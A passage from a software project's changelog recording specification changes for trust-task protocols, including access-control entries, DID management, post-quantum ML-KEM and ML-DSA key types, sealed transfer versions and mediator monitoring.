    acl/show/0.3 on purpose (its aclEntry pins AclEntry 0.3) and is allowlisted.
  - Regenerated the Rust, TypeScript, Go and Dart bindings.

  acl/grant is not bumped: without `extends` it would move about a hundred
  references, the example applications' pins among them, and with `extends` it
  cannot take the new list bounds. A party that wants to amend an entry it has
  just granted reads it with acl/show/0.4 first.

- **vtc/badges/claims**: Create 0.2 registers a holder-minted code by its digest, and names the digest (#1606)

claims/create 0.2 takes an optional codeDigest: the community records it in
  place of generating a code and answers no code, so the response's code is
  optional. Every code's digest is a SHA-256 multihash over its ASCII bytes,
  DigestMultibase-encoded, and redeem 0.1 names it. A digest the community
  already holds is refused with digestInUse. The 128-bit floor stays a
  requirement on whoever mints the code.

- **did-management/did**: Rollback 0.2 names the head it was decided against, and register checks an owner update extends the log (#1605)

rollback 0.2 requires expectedHeadDigestMultibase, the digest of the head entry
  the requester saw; the host refuses with headMismatch when its head differs,
  atomically with the trim, so a rollback discards exactly what its requester
  saw. Rewriting a published version is kept for key-compromise recovery and
  stated as a hazard. register 0.1 restores the retired publish task's check
  that an owner update extends the log it replaces.

- **vtc/join-requests,vtc/vetting**: Vetting checks hold of the counted set, and a repeated withdrawal matches on id, digest and sender (#1604)

manifest 0.4 says the vetting requirement is met when some set of eligible
  statements satisfies count, method floors, independence caps and commitment
  consistency together, so one more statement never fails a met requirement.
  vetting/show 0.1 reads counted, commitmentsConsistent and independenceOk of
  that set. revoke-statement 0.1 item 7 treats a notice as a repeat only when
  statementId, digest and sender all match.

- **vtc/join-requests**: A community can reject a deferred request, and the stale submit and ceremony text is corrected (#1603)

decide 0.1 may reject, never approve, a deferred request, so a maintainer has
  an exit for one as withdraw 0.1 already says. submit 0.3 no longer says every
  submission creates a pending request and cites decide for review, not the
  retired approve. The member-onboarding ceremony's supplement note no longer
  says deferred has no exit, and records that a submit/0.3 version waits on
  trustoverip/dtgwg-trust-tasks-spec#52.

- **acl**: Bound an amendment by its delegatedBy granter, and suspend an entry queued for review (#1602)

acl/update 0.4 item 5 also bounds the amended entry by the entry's delegatedBy
  granter; an amendment beyond it is refused with delegationExceedsGranter or
  re-delegates the entry to the amending party. acl/grant 0.4 item 9 and
  CONVENTIONS section 9 agree that an entry queued for review authorizes nothing
  until reviewed.

- **vtc/members**: Removal ends the access-control entry and keeps the last role assigner (#1601)

admin-remove and self-remove now end the removed member's access-control
  entry and apply role/set item 10 first, refusing with lastRoleAssigner when the
  removal would leave no live holder of vtc.roles.assign, or fewer than the
  consent threshold. make-membership's removed-member example no longer says an
  entry survives removal.

- **task-consent/request**: Refuse a pending task whose approval threshold cannot be met (#1600)

An executor counts the currently enrolled members of approverSet, leaving out
  the requester under excludeRequester, before raising any request. If that is
  below minApprovals it raises none and refuses the pending task as it would a
  policy deny. While a request is pending it ends the task if enrolment shrinks
  below the threshold. Prose only; no schema change.

## 0.32.0 — 2026-12-17


### Added

- **rs, ts, go, dart**: A proof may be a proof set, in all four libraries (SPEC §4.7.4) (#1587)

Lands on main the change reviewed and merged as #1586, which merged into
  framework-spec/bump after #1584 had already been squashed into main, so it
  never reached main. Cherry-picked unchanged from 67fcefe20.

- **vta/dids/posture/set**: One cryptographic posture per identity: classical, hybrid or pq (#1581)

An identity declares one cryptographic posture, and the VTA derives from it
  the post-quantum keys it publishes, the document entries that advertise them
  and what it refuses. This replaces per-key choices (update 1.3/1.4 members,
  keys/add per algorithm, per-service accept edits) that clients, templates and
  VTAs each made, and that other parties each read differently.



### Build & CI

- **ts**: Retry the baseline npm pack in the API compatibility check (#1582)

Right after a publish, npm view already reports the new version while the
  registry is not yet serving its tarball, so npm pack failed and the check
  crashed with an empty error (it ran with --silent). That failed the
  Release PR #1573 two minutes after 0.31.32 was published. The baseline
  pack is now retried for a minute (6 tries, 10 s apart), and a last
  failure reports npm's own error.



### Documentation

- **spec**: Regenerate SPEC.md from the canonical spec at d824927a7456 (#1584)

* docs(spec): regenerate SPEC.md from the canonical spec at d824927a7456

  Moves the canonical framework specification pin in `scripts/framework-spec-source.json` from
  `26597aabe140` to `d824927a7456` (canonical `main`) and regenerates SPEC.md from it.

  Canonical changes in this range: https://github.com/trustoverip/dtgwg-trust-tasks-spec/compare/26597aabe1406b9ed8035ff264cc6eadef6149f8...d824927a74569674a4489208279ff2600bc1fc50

  Review the SPEC.md diff as the text trusttasks.org will serve once this merges. If the
  registry build fails on a `/SPEC.md#…` link, update the link or add the old anchor to
  `scripts/framework-spec-legacy-anchors.json` on this branch, then run
  `npm run generate-framework-spec` and commit the result.

  Opened by .github/workflows/framework-spec-bump.yml.



### Specifications

- **vta/contexts/secrets**: Carry the post-quantum key types, and the mlkem768x25519 seed's exported form (#1597)

* spec(vta/contexts/secrets): carry the post-quantum key types, and the mlkem768x25519 seed's exported form

  vta/contexts/secrets/1.0's keyType listed ed25519, x25519 and p256 only, so a
  service operating an identity with ML-DSA, ML-KEM-1024 or the TSP
  MLKEM768-X25519 key could not be handed them. The enum gains mldsa44/65/87,
  mlkem1024 and mlkem768x25519 (appended values, in place).

  keys/_shared/0.5 §10.4 defined no exported form for the MLKEM768-X25519 seed,
  since no multicodec names it. It is released as the bare 32-byte seed under
  base64url (multibase u) with keyType beside it, selected by keyType and never
  by prefix. A later version moves to a registered seed codec, as §10.1's
  public key does.

- **keys**: Keys/_shared 0.5 history notes 0.4 §9's withdrawal by #1578 (#1583)
- **messaging/account**: Per-account requirePq opt-in for post-quantum protection (#1580)

Adds requirePq (boolean, default false) to messaging/account add, update,
  get and list 0.3 through messaging/_shared/0.5. While it is on, the
  mediator refuses messages for the account that it classifies as classical
  or unencrypted (monitor/event 0.4 rule 11) and sends the sender a DIDComm
  problem report e.p.trust.crypto.pq-required. An unclassifiable message
  (HPKE TSP to a VID with several encryption keys) is not refused. The
  account's own controller may always set or clear it. update and add 0.3
  declare no extends, so a mediator that ignores requirePq refuses the
  request rather than silently leaving the account unprotected. list 0.3
  bounds cursor at 1024.

- **external/credentials/issue**: Seal to a key the request carries, never a published one (#1578)

* spec(external/credentials/issue): seal to a key the request carries, never a published one

  issue 0.5 (draft, unreleased) took its version 3 sealing key from an
  MlKem1024SealedTransferKey2026 method the caller's DID document published.
  A published key of that type tells everyone who resolves the DID that it
  receives sealed transfers, is one long-lived key every answer is sealed to,
  and must be delivered to whatever opens the answers. None of that is needed:
  the caller is always the party asking.

  - issue 0.5: a required `sealingKey` payload member, the raw ML-KEM-1024
    encapsulation key, fresh per request and covered by the request's proof.
    The custodian checks it first (length, FIPS 203 encapsulation key check,
    `sealingKeyInvalid`), seals version 3 to it alone, never to a DID-published
    key and never version 2 or 1. When the caller's DID lists an ML-DSA
    authentication key, the request's proof is made by one. The consumer keeps
    the decapsulation key in memory for one request (forward secrecy) and the
    same key across a retry of the same document.
  - vta/webvh/dids/update 1.4 (draft, unreleased): drop `mlKem1024SealingKey`
    and its response members; an agent may list no X-Wing keys.
  - keys/_shared/0.4: remove CONVENTIONS §9 (unreleased); §7.4 stays.

  Drafts not yet in a released library, so edited in place.

- **vta/webvh/dids/update**: Let an agent offer the version 3 sealing key alone (#1577)

Version 2's post-quantum half is ML-KEM-768, which is not a CNSA 2.0
  parameter set; version 3's ML-KEM-1024 is, and a sender that seals to
  DID-published keys already prefers a version 3 key. An agent may
  therefore decline to list X-Wing keys at all: it refuses
  xwingKeyAgreement: true with the new xwingKeyNotOffered code and still
  serves false, which removes any X-Wing method, a derived one included.

- **keys**: Post-quantum sealing keys no classical secret determines (#1575)

The X-Wing key of keys/_shared CONVENTIONS §7, as vta/webvh/dids/update
  1.2 and 1.3 derive it, is computed from the DID's X25519 key-agreement
  secret. That secret's public key is published beside it, and a quantum
  adversary recovers the secret from it - and with it the X-Wing key - so a
  v2 bundle sealed to such a key is no safer than a v1 one.

  - keys/_shared CONVENTIONS §7.4 (0.2 and 0.4, in place): a sealing key
    MUST NOT be computable from a secret whose public key is classical.
  - keys/_shared/0.4 CONVENTIONS §9: MlKem1024SealedTransferKey2026, an
    ML-KEM-1024 key for sealed transfer v3, apart from the §8 DIDComm key
    (raw key, no multicodec prefix, listed after every X25519 and §8 method).
  - vta/webvh/dids/update/1.4: every post-quantum key is minted by the agent,
    never derived; xwingKeyAgreement replaces a derived X-Wing key;
    mlKem1024SealingKey lists the v3 key; derivedXWingKey and
    sealingKeyNotHeld. It does not extend 1.3, whose xwingKeyAgreement
    derives the key this version withdraws.
  - external/credentials/issue/0.5: seal v3 to a published ML-KEM-1024
    sealed-transfer key ahead of X-Wing and X25519; a caller that publishes
    one refuses anything else.

  Libraries regenerated.

## 0.31.33 — 2026-12-16


### Added

- **keys/sign-http-message**: RFC 9421 HTTP message signatures from a custodian-held key (#1574)

Adds keys/sign-http-message/0.1. A producer sends the covered components
  of an HTTP message, each one's identifier and its canonicalised value, and
  the few signature parameters it may choose (label, keyid, nonce, tag,
  lifetime). The custodian checks every component, writes created, expires,
  alg and by default keyid itself, builds the RFC 9421 signature base, signs
  it and returns the Signature-Input and Signature members. The custodian
  signs nothing but a base it built, so the task is not a general oracle,
  and it sees the origin a signature is for.

  - The algorithm comes from the key type: ed25519 -> ed25519,
    p256 -> ecdsa-p256-sha256 (r || s). ML-DSA keys are refused because the
    HTTP Signature Algorithms registry names no ML-DSA algorithm, and x25519
    keys are always refused.
  - Every signature must cover @authority or @target-uri, so it names its
    origin. A custodian may restrict keys to origins, tags and message types.
  - The content is covered by Content-Digest (RFC 9530): sha-256 or sha-512
    only, checked for shape. The content never travels.
  - The worked example is real. It is Ed25519 with RFC 9421's
    test-key-ed25519 over the RFC's test request, so an implementation
    reproduces it byte for byte.

  device/_shared/0.2 Capability gains signHttpMessage, appended.

## 0.31.32 — 2026-12-15


### Added

- **vta/dids/attest**: Sign an attestation artefact as a key-role identity, with every attestation key as a proof set (#1568)

* feat(vta/dids/attest): sign an attestation artefact as a key-role identity, with every attestation key as a proof set

  A new task, vta/dids/attest/0.1: a caller entitled to a key-role
  identity's seal sends an unsigned credential or status list and the kind
  it says it is; the VTA parses it as an attestation artefact of that kind
  issued by that identity (VTI-KEY-080, VTI-KEY-082), refuses anything
  else, signs it with every active attestation key under the cryptosuite
  each key's algorithm decides, attaches the proofs as a proof set
  (VTI-KEY-103), and records what it signed, for whom and under which
  authority (VTI-VTA-006) before returning it.

  This is the constrained operation VTI-VTA-009 and VTI-KEY-111 require:
  a VTC or VTN whose attestation keys its VTA holds obtains its
  credentials and status lists through it, and a VTA's own issuance at
  level 2 and 3 follows the same rules. It is gated by the
  sign-attestation capability, registered in the VTI specification's
  Appendix C.2 by a companion change.

  The caller names no key and no cryptosuite, so it can neither obtain an
  artefact missing the post-quantum proof VTI-KEY-222 verifiers require
  nor a lone proof to strip from a set. A level-1 identity is refused
  (vta/dids:notKeyRoleIdentity). Five task-specific codes are added:
  notAttestationArtefact, issuerMismatch, proofPresent, noAttestationKey
  and keyUnavailable.

  ecdsa-jcs-2019 (W3C Data Integrity ECDSA Cryptosuites, for a p256
  attestation key) joins the casing allowlist's external values.

  TS, Go and Dart bindings regenerated; the Rust codegen emits no module
  for a spec outside the prebuilt list.



### Specifications

- **device**: Register signAttestation in Capability, appended (#1571)

device/_shared/0.2's Capability gains signAttestation, appended after
  credentialPresent so no existing value moves. It is the capability
  vta/dids/attest/0.1 is gated by (VTI Appendix C.2 sign-attestation):
  signing an attestation artefact as a key-role identity the agent holds,
  with every active attestation key, through that task only. Without it a
  device listing carries the capability under ext.

  A released shared schema may gain an appended enum value in place, as
  pcsVoter (#835) and credentialPresent (#871) did, so the component keeps
  its version. All four libraries regenerated.

- **vta/webvh/dids/update**: 1.3 lists an ML-KEM-1024 key-agreement key and the hybrid post-quantum DIDComm profile (#1570)

An existing did:webvh identity gains post-quantum DIDComm in a new entry of
  the same log: mlKem1024KeyAgreement asks the agent to mint and hold an
  ML-KEM-1024 key-agreement key (keys/_shared/0.4 §8), listed after every
  X25519 method; pqHybridDidcomm adds didcomm/v2;env=pq-hybrid to every
  DIDCommMessaging accept list. Removing the last ML-KEM key also removes
  the profile in the same entry (vta/dids/_shared/0.4 §14 item 8). New
  errors mlKemKeyNotHeld and pqHybridKeyUnavailable.

- **vta/webvh/dids/update**: 1.2 lists or removes a derived X-Wing key-agreement key (#1569)

`external/credentials/issue/0.4` seals post-quantum sealed transfer v2 to an
  `XWingKeyAgreementKey2026` method in the recipient's DID document
  (keys/_shared/0.2 CONVENTIONS §7), but a did:webvh created without one has no
  way to gain it except a whole replacement document carrying a key the caller
  computed — a key a sender then seals to, chosen by someone other than its
  holder.

  1.2 adds `xwingKeyAgreement` (boolean). `true` lists the key the agent derives
  from the DID's X25519 key-agreement secret, so every holder of that secret
  opens what is sealed to it and no new secret is stored or delivered; `false`
  removes every X-Wing method. The derivation is fixed here, with a test vector:
  DeriveKeyPair of the HPKE X-Wing KEM (0x647a) over
  SHA-256("vta-sealed-transfer/v2/kem-from-x25519-ka" || 0x00 || sk_x25519).

  The method goes under `keyAgreement` after every X25519 method: it has no
  multicodec prefix, so a DIDComm or TSP stack that takes the first entry
  decoding as X25519 could otherwise read it as one. The term is defined in
  `@context`. A supplied document's X-Wing method must be the derived key. An
  agent that replaces the X25519 key re-derives the X-Wing one in the same
  entry. New code `xwingKeyUnavailable`; the response reports
  `xwingKeyAgreement`. Only adds, so 1.2 extends 1.1. TS, Go and Dart
  regenerated; vta/webvh/* is consumer-side only in Rust.

- **messaging**: Classify HPKE-sealed TSP by the receiver's key; count only transit in stats/show 0.2 (#1567)

monitor/event 0.4 rule 11 called every sealed TSP message classical, but
  TSP Rev 3 has a post-quantum HPKE KEM (MLKEM768-X25519). Its ciphertext
  code is shared with X25519 and only the encapsulated key's length
  differs, which a receiver splits by its own key type; so the mediator
  classifies an HPKE-sealed TSP message by the KEM of the key that opens
  it (its own, or the receiver VID's published encryption key), and omits
  the class when it cannot resolve it. Sealed-box TSP stays classical,
  plaintext-payload TSP unencrypted.

  stats/show 0.2 totals.receivedByEnvelope now counts only the messages
  the mediator accepted for another party (stored or relayed onwards). A
  console's own polling and other traffic to the mediator diluted the
  share; a mediator MAY report its own traffic under ext. The sum is no
  longer said to be bounded by receivedCount, which counts stored
  messages only.

  Prose and descriptions only; no schema shape changes. Bindings
  regenerated.

- **messaging**: Monitor/subscribe 0.3 opts in to monitor/event 0.4 batches (#1566)

Consumers dispatch monitor batches on their exact Type URI (the TDK's
  decode_monitor_event and the JS plugin return nothing for an unknown
  one), and the mediator binds the event version to the subscribe version:
  subscribe 0.1 -> event 0.2, subscribe 0.2 -> event 0.3. Event 0.4 (#1564)
  therefore needs a subscribe version that asks for it, or every shipped
  console would silently drop every batch.

  messaging/monitor/subscribe 0.3 (extends 0.2): same request and response
  as 0.2. Consumer rule 6 binds subscribe 0.3 -> event 0.4 and requires a
  mediator to keep sending 0.3 batches to 0.2 subscriptions and 0.2 batches
  to 0.1 subscriptions. Producer rule 6: a 0.3 subscriber also reads 0.3
  batches, since a 0.2-only mediator serves its request as 0.2.

  Adds `filter.envelopes` (EnvelopeProtection[]): `_shared/0.4` (unreleased)
  gains MonitorFilter = the 0.3 filter plus `envelopes`. ["classical",
  "unencrypted"] watches for downgrades; unclassified events never match.
  The four carried arrays keep no maxItems, since extends cannot narrow a
  bound; their schema-bounds baseline entries move from _shared/0.3 to 0.4.

  monitor/event 0.4 prose: sent only to subscriptions opened or last
  renewed with subscribe 0.3; drops the claim that older subscribers read
  0.4 batches.

  Regenerates the Rust, TypeScript, Go and Dart bindings.

- **messaging**: Report post-quantum envelope protection (monitor/event 0.4, stats/show 0.2) (#1564)

A mediator can classify every DIDComm v2 envelope it handles without
  decrypting it, from the JWE protected-header `alg`: hybrid ML-KEM + ECDH
  algorithms (ECDH-ES/1PU+MLKEM768/1024+A256KW) or classical ECDH. These
  versions let it report that, so a console can show per-message PQC status
  and a running PQC share.

  messaging/_shared/0.4/mediator-ops (new): EnvelopeProtection
  (pqHybrid | classical | unencrypted; absence = unknown), PqKem
  (mlkem768 | mlkem1024), EnvelopeCounts, PqKemCounts, and MonitorEvent
  = the 0.3 MonitorEvent plus optional `envelope` and `pqKem`. Every other
  shape stays in _shared/0.3 and is referenced, not copied.

  messaging/monitor/event 0.4 (extends 0.3): `events` items gain `envelope`
  and `pqKem`, set on `received` and, where known, on the message's later
  events; always the message as it arrived. Weakest layer wins across the
  envelope addressed to the mediator and any JWE it relays. No opt-in, so
  monitor/subscribe is unchanged; 0.2/0.3 subscribers route 0.4 batches.

  messaging/stats/show 0.2 (extends 0.1): `totals.receivedByEnvelope`
  (EnvelopeCounts), `totals.receivedByPqKem` (PqKemCounts), and
  `postQuantum` {supported, kems, advertised, acceptProfile}.

  Regenerates the Rust, TypeScript, Go and Dart bindings.

## 0.31.31 — 2026-12-15


### Specifications

- **sealed-transfer**: V3 recipients over ML-KEM-1024 (mlKem1024Key) (#1558)

New versions let a recipient ask for sealed transfer v3: ML-KEM-1024 / HKDF-SHA384 / AES-256-GCM (CNSA 2.0 parameter sets), info `vta-sealed-transfer/v3`, carried as a 1568-byte `mlKem1024Key`:

  - provision/integration 0.5
  - vta/attestation/mnemonic-export 1.3
  - keys/import-wrapping-key 0.3
  - vtc/storage/credentials/recipient 0.4

  A key that fails to decode is an error, never a fallback; a request with both `kemKey` and `mlKem1024Key` is refused (enforced by the provision/integration 0.5 schema; prose-only in mnemonic-export 1.3, which extends 1.2). Published versions are untouched. All four bindings regenerated; `npm run check` passes.

- **vta/dids**: Keys/retire 1.3 and keys/revoke 1.3 name ML-KEM keys (#1562)

#1553 moved the key-role tasks to vta/dids/_shared/0.4 but left
  keys/retire and keys/revoke at 1.2 on 0.3, whose KeyType has no
  mlkem768 or mlkem1024. This adds the versions that close that gap.

  - keys/retire 1.3 and keys/revoke 1.3 reference vta/dids/_shared/0.4
    and keys/_shared/0.4, extend 1.2, and can name and report ML-KEM keys.
  - A revoked ML-KEM key's replacement is an ML-KEM key of the same or a
    higher parameter set (mlkem1024 for mlkem1024; mlkem768 or mlkem1024
    for mlkem768); x25519 and ML-KEM never replace each other
    (unsupportedKeyType). CONVENTIONS 0.4 §14 item 7, §9.3.
  - A change that leaves no ML-KEM key under keyAgreement removes any
    post-quantum key-agreement advertisement (for example an accept entry
    on the messaging service) in the same version (§14 item 8).
  - keys/rotate 1.3 (draft, unreleased): drop the autoRetire: false
    refusal for ML-KEM rotations and the rotate-instead-of-revoke rule;
    completion and abort go to retire 1.3, compromise to revoke 1.3.
  - retire 1.2 / revoke 1.2 keep refusing ML-KEM keys with
    vta/dids:unsupportedKeyType (§14 item 6).
  - CONVENTIONS 0.4 intro and task list name retire 1.3 and revoke 1.3.

  Bindings regenerated in TypeScript, Go and Dart (the Rust prebuilt list
  does not carry these modules).

- **keys**: ML-KEM-768 and ML-KEM-1024 key types, messaging role and Multikey publication rule (#1553)

* spec(keys): ML-KEM-768 and ML-KEM-1024 key types, messaging role and Multikey publication rule

  `KeyType` gains `mlkem768` and `mlkem1024`, appended at the end of the
  enumeration. Public keys are multicodec `mlkem-768-pub` (0x120c) and
  `mlkem-1024-pub` (0x120d); private keys `mlkem-768-priv` (0x1314) and
  `mlkem-1024-priv` (0x1315), all still draft. ML-KEM-1024 is the parameter
  set CNSA 2.0 requires; ML-KEM-768 is published beside it for transition.

  New shared versions (published ones are not edited):

  - `keys/_shared/0.4`: `key-record` with the two key types. CONVENTIONS.md
    §8 publishes an ML-KEM key as a `Multikey` under `keyAgreement` only, and
    makes a decode or length failure an error: a sender never falls back to
    X25519 or to the other parameter set.
  - `vta/dids/_shared/0.4`: `key-roles` re-pinned; CONVENTIONS.md §2.2 admits
    `mlkem1024` and `mlkem768` for the messaging role beside `x25519`.
  - `vta/_shared/0.12`: `did-template` with both appended to the `algorithms`
    lists.

  New task versions, only those whose wire carries a key type, each extending
  its predecessor:

  - keys: create 0.4, import 0.5, list 0.5, show 0.4, set-exportability 0.4,
    export-secret 0.4. sign, sign-jws and sign-document name no KEM key.
  - vta/dids: create 1.4, keys/add 1.4, keys/list 1.2, keys/rotate 1.3,
    recover 1.4, update 1.3, upgrade 1.3. keys/retire and keys/revoke stay at
    1.2 until a VTA handles a version that names a KEM key.
  - vta/did-templates: create, get, list, update 3.4.

  keys/create 0.4 and vta/dids/keys/add 1.4 carry ML-KEM examples and
  invalid-example fixtures rejecting `mlkem512` and a mis-cased name.

  Bindings regenerated in all four languages.

## 0.31.30 — 2026-12-13


### Added

- **acl**: Add acl/lift-revocation, and subjectRevoked in acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2 (#1554)

* feat(acl): add acl/lift-revocation, and subjectRevoked in acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2

  A maintainer that revoked a subject kept no record of it, so a revoked key
  could be granted again, rotated onto, or written as a hand-off's successor.
  This has happened at a VTA. The VTI specification now has maintainers keep a
  revocation record (VTI-ACL-083 - 089, trustoverip/dtgwg-vti-spec#186). These
  versions carry the refusal and the lift on the wire.

  - acl/grant 0.4, acl/update 0.4 and acl/swap-key 0.2 each add one error
    code, subjectRevoked. A maintainer that keeps revocation records returns
    it for a write that would give a revoked subject authority within its
    revoked scope. Each version extends its predecessor (no member changes,
    every error code kept). The older versions stay.
  - acl/lift-revocation 0.1 is new. It is the only way to remove a record: an
    administrator whose act scope covers the whole record, never the subject,
    audited before the commit. It writes no entry. noRevocationRecord does
    not reveal records outside the caller's scope.

  All four libraries regenerated.

## 0.31.29 — 2026-12-12


### Specifications

- Admit 4,096-character DIDs in vta/dids, persona, did-management, auth, vtc recipient and rooms (#1552)

* spec(vta/dids): get and resolve take a DID of up to 4,096 characters

  Applies the registry's DID bound (#1541) to vta/dids/get and
  vta/dids/resolve, so an ML-DSA-65 or ML-DSA-87 did:key (up to 3,552
  characters) can be summarised or resolved.

  - vta/dids/get 0.2: request `did` maxLength 2,048 -> 4,096.
  - vta/dids/resolve 0.2: request `did` maxLength 2,048 -> 4,096 (still a
    DID, not a DID URL); maxDocumentBytes.request 8,192 -> 32,768, since a
    request from an ML-DSA-87 did:key issuer carries that DID, its proof's
    DID URL and an ML-DSA-87 signature beside the DID to resolve.

  Both declare extends 0.1: each change only loosens a bound.

  Bindings regenerated in all four languages.

- **git-ns**: Signing DIDs admit 4,096 characters (git-ns/_shared 0.7) (#1544)

git-ns/_shared/0.7 raises Did from 2,048 to 4,096 characters, so an
  ML-DSA-65 or ML-DSA-87 did:key fits. 21 git-ns tasks whose wire reaches Did
  get a new version re-pinned to it. Fourteen declare extends on their
  predecessor. Seven do not, because as the latest versions they now declare
  the cursor or array bounds the schema-bounds baseline excused in their
  predecessors, and that narrows the schema. The response examples that
  carried an older version's Type URI now name their own version, which
  clears 14 spec-examples baseline entries.

  Bindings regenerated in all four languages.

- **hcp**: Management Client keys and a site peer DID admit 4,096-character DIDs (#1543)

A DID member admits 4,096 characters (CONTRIBUTING-SPECS.md "DID and DID
  URL members", #1541), so an ML-DSA-65 or ML-DSA-87 did:key (up to 3,552)
  fits. Published versions are not edited; new ones:

  - hcp/_shared/0.3 management-client-key: `Did` 2,048 -> 4,096; every
    other definition unchanged from 0.2.
  - hcp/management-client/get, set and removal-notice 0.2: re-pin
    hcp/_shared/0.3; set's primaryOnly and fixedByProvider
    `details.current` admit 4,096 too.
  - hcp/grants/fetch-request 0.2: `sitePeerDid` 2,048 -> 4,096.

  Each declares `extends` its 0.1: a larger maximum only loosens a bound.
  HCP defines neither a Management Client object nor this operation, so
  no hcp-drift mapping or allowlist entry is involved.

  Bindings regenerated in all four languages.

- **messaging/mux**: A mux DID admits 4,096 characters and a proof's verificationMethod 8,192 (#1542)

Applies the registry's DID bound (#1541) to the mux family.

  messaging/mux/_shared/0.2 raises MuxDid from 2,048 to 4,096 characters
  and MuxDataIntegrityProof.verificationMethod, a DID URL, from 2,048 to
  8,192, so an ML-DSA-65 or ML-DSA-87 did:key (up to 3,552 characters; its
  DID URL repeats the key, about 7,100) fits. Every other definition is
  0.1's.

  New task versions, each re-pinned to _shared/0.2 and declaring
  extends 0.1: admin-list, admin-revoke, admin-revoke-all, attach,
  connections, detach, event, grant, list, notice, revoke, revoke-all and
  update 0.2. ack names no DID and is not bumped.

  maxDocumentBytes rises to 8 MiB where the longest DIDs no longer fit the
  0.1 bound: admin-list and connections responses, and event, attach and
  grant requests. Their rationales say how.

  Bindings regenerated in all four languages.

- **keys**: Keys/sign-document 0.5 admits ML-DSA-65 and ML-DSA-87 did:key signers (#1539)

keys/sign-document 0.5 extends 0.4 and raises the signer DID bound
  (`$defs/Did`, used only by the response's `signerDid`) from 2,048 to 4,096
  characters, so a document can be signed as the did:key of every key type
  the keys family defines. 0.4 refused an ML-DSA-65 or ML-DSA-87 did:key
  signer with failedPrecondition; 0.5 drops that refusal and keeps the one
  for a signer DID longer than the new bound.

  Greatest did:key length per keys family key type (did:key:z + base58btc of
  a two-byte multicodec varint and the public key, all 0xff bytes):
  ed25519 56, x25519 56, p256 (compressed) 57, mldsa44 1,804,
  mldsa65 2,678, mldsa87 3,552. 4,096 admits ML-DSA-87 with 544 characters
  to spare and keeps the member bounded.

  A larger maxLength only loosens a bound, so 0.5 declares extends: "0.4".
  Everything else (request, cryptosuites, proof, error codes, document
  size bounds) is 0.4's; the maxDocumentBytes rationale notes the extra
  did:key bytes still fit within the response bound. 0.4 is superseded by
  0.5 through the lifecycle rule. A new invalid example refuses a 4,097
  character signerDid.

  Bindings regenerated in all four languages.

## 0.31.28 — 2026-12-12


### Specifications

- **keys**: Declare keys:invalidArgument on the 0.2 tasks that already require it (#1537)

revoke/0.2, show/0.2, show/0.3, export-secret/0.2, export-secret/0.3,
  set-exportability/0.2, set-exportability/0.3 and sign-csr/0.2 all require
  keys:invalidArgument for a DID URL keyId sent with keyOwner (category
  conventions 6.3 item 3, restated in each Changes from 0.1) but none
  declared it, which conventions 1 requires. Declare it, state the consumer
  requirement (marked as added after first publication), and list it among
  the failures. Additive, in place, as in #1528.

- **keys**: Keys/sign-document 0.4 signs with mldsa44-jcs-2024 and mldsa65-jcs-2024; vta/dids/keys/add 1.3 declares the family codes it reaches (#1538)

* spec(keys): keys/sign-document 0.4 signs with mldsa44-jcs-2024 and mldsa65-jcs-2024; vta/dids/keys/add 1.3 declares the family codes it reaches

  keys/sign-document 0.4 succeeds 0.3 and admits the two ML-DSA suites W3C
  Quantum-Resistant Cryptosuites defines, beside 0.3's eddsa-jcs-2022 and
  mldsa87-jcs-2024:

  - mldsa44-jcs-2024 for an mldsa44 key: ML-DSA-44 over the JCS hash data with
    SHA-256 (64 bytes);
  - mldsa65-jcs-2024 for an mldsa65 key: ML-DSA-65 with SHA-384 (96 bytes).

  Both write proofValue base64url without padding (`u`), as the draft's
  DataIntegrityProof section requires for its suites. eddsa-jcs-2022 and
  mldsa87-jcs-2024 keep base58btc (`z`). The encoding is written per suite: the
  proofValue pattern admits either base, and an if/then/else on Proof ties `u`
  to the two W3C ML-DSA suites and `z` to the other two, so a proof in the wrong
  base fails the response schema. The key still decides the suite, the request
  is 0.3's, and 0.3's refusal of a signer DID longer than 2,048 characters stays
  (an ML-DSA-44 did:key fits; ML-DSA-65 and ML-DSA-87 ones do not). No RDFC
  suite is admitted.

  0.3 declined mldsa44 because it fixed every proofValue as base58btc. VTA
  key-role identities need a proof from each ML-DSA attestation key a DID
  publishes (VTI-KEY-222), and TDK 0.10.2 (affinidi-tdk-rs #1231) emits the W3C `u`
  encoding, so 0.4 admits them as the draft defines them.

  0.4 does not declare extends: "0.3". Widening the proofValue pattern and adding
  the if/then/else are not additions the declared-extension rule admits (the
  build refuses the declaration). References to keys/sign-document 0.2 and 0.3
  in keys/sign-jws 0.3 and six vtc/* specs were moved to 0.4 with
  `npm run fix-stale-references`. The casing allowlist names the two suite
  identifiers as W3C Quantum-Resistant Cryptosuites values.

  vta/dids/keys/add 1.3 extends 1.2 and declares the two family codes 1.2 could
  reach but did not declare (CONVENTIONS.md §17): vta/dids:methodNotEligible,
  for a held identity whose method has no eligible profile, and
  vta/dids:assuranceLevelMismatch, for an addition that would render a level-3
  identity at a lower level. Its conformance items say when each is sent. The
  payload schema is 1.2's. vta/dids/update 1.2 and vta/dids/upgrade 1.2 already
  declare both codes and are unchanged.

  Bindings regenerated in all four languages.

## 0.31.27 — 2026-12-11


### Specifications

- **keys**: ML-DSA-87 key type and JOSE algorithm, and keys/sign-document 0.3 with mldsa87-jcs-2024 (#1531)

* spec(keys): ML-DSA-87 key type and JOSE algorithm, beside ML-DSA-44 and ML-DSA-65

  `KeyType` gains `mldsa87` and `SignAlgorithm` gains `ML-DSA-87`, each appended
  at the end of its enumeration. The basis is RFC 9964, which registers the JOSE
  algorithm `ML-DSA-87` and the JWK key type `AKP`, and the multicodec table's
  `mldsa-87-pub` (0x1212) and `mldsa-87-priv-seed` (0x131c), both still draft.

  W3C Quantum-Resistant Cryptosuites defines no ML-DSA-87 cryptosuite and Trust
  Spanning Protocol defines no ML-DSA-87 binding. This change invents neither:
  the prose that names the ML-DSA-44 suites and the TSP ML-DSA-65 requirement
  says so, and that an `mldsa87` key makes no Data Integrity proof and signs no
  TSP message. It is reached through JOSE.

  New shared versions (published ones are not edited):

  - `keys/_shared/0.3`: `key-record` (`KeyType` + `mldsa87`) and
    `sign-algorithm` (+ `ML-DSA-87`); otherwise 0.2.
  - `vta/dids/_shared/0.3`: `key-roles` re-pinned to `keys/_shared/0.3`;
    CONVENTIONS.md §2.2 admits `mldsa87` for the signing roles; the method
    profiles are carried over unchanged.
  - `vta/_shared/0.11`: `did-template` with `mldsa87` appended to both
    `algorithms` lists and `RoleLayout` from `vta/dids/_shared/0.3`.

  New task versions, only those whose wire carries a key type or algorithm:

  - keys: create 0.3, import 0.4, list 0.4, show 0.3, set-exportability 0.3,
